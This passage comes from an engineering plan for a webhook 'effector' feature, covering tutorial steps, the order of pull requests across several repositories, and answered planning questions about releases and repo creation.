   - Try a rule targeting `webhook-endpoint:audit`: it is refused (target not allowed).
8. **Check your work**, plus accordions:
   - Why the URL lives in the file and isn't overridable: a URL change is `unsafe`, and this agent runs `apply_safe`.
   - Signed webhooks (`webhook-signature`).
   - What data an effect carries.
   - `remote_config.mode`.
9. **Next steps:** CardGroup links to the Plugins tutorial and to the effector reference docs, once they exist.

## 7. Delivery

The repos go in this order. Each is one PR under about 1000 changed lines excluding tests, implemented with `/lisa:lisa` and reviewed with `/ccf-review:review`. Lisa pushes as the bot only.

0. **local-dev: lock `slate-agent` (D10).** Done: local-dev#142, merged 2026-12-15.
1. **effector-webhook.** You make the initial commit (Q1). Release `v0.1.0` after merge.
2. **demo-inbox.** Needs Q2 (repo creation). Release `v0.1.0`.
3. **local-dev.** Needs 1 and 2 released, and the effector-capable api/agent/ui images (Q3).
4. **demo-portal.** Needs 3 merged to `LOCAL_DEV_REF`. Its deploy also moves running sandboxes to that local-dev.
5. **docs.** Needs 4 deployed. Screenshots come from a fresh sandbox. The PR also updates `tutorials/plugins.mdx`: its "no plugins" copy and three screenshots now show the `webhook` effector from the file ([§4](#4-local-dev)). Its `apply_all` copy is fixed separately, before this.

Tests and lint run in the foreground. local-dev's `effector-e2e` tears its stack down.

## 8. Answered questions

- **Q1.** You make the initial commit on `effector-webhook` `main`.
- **Q2.** The `demo-inbox` repo is agreed (D1). I will confirm with you right before creating it.
- **Q3.** The work starts after effectors are merged and released, so the defaults are final api 0.23 / agent 0.10 / UI releases, not RCs. api v0.23.0 and agent v0.10.0 were released on 2026-12-15; effector-webhook builds against them.
- **Q4.** The effect label is `dispatch`.
- **Q5 (D10).** Fix both, first: done in local-dev#142 (§4.1).
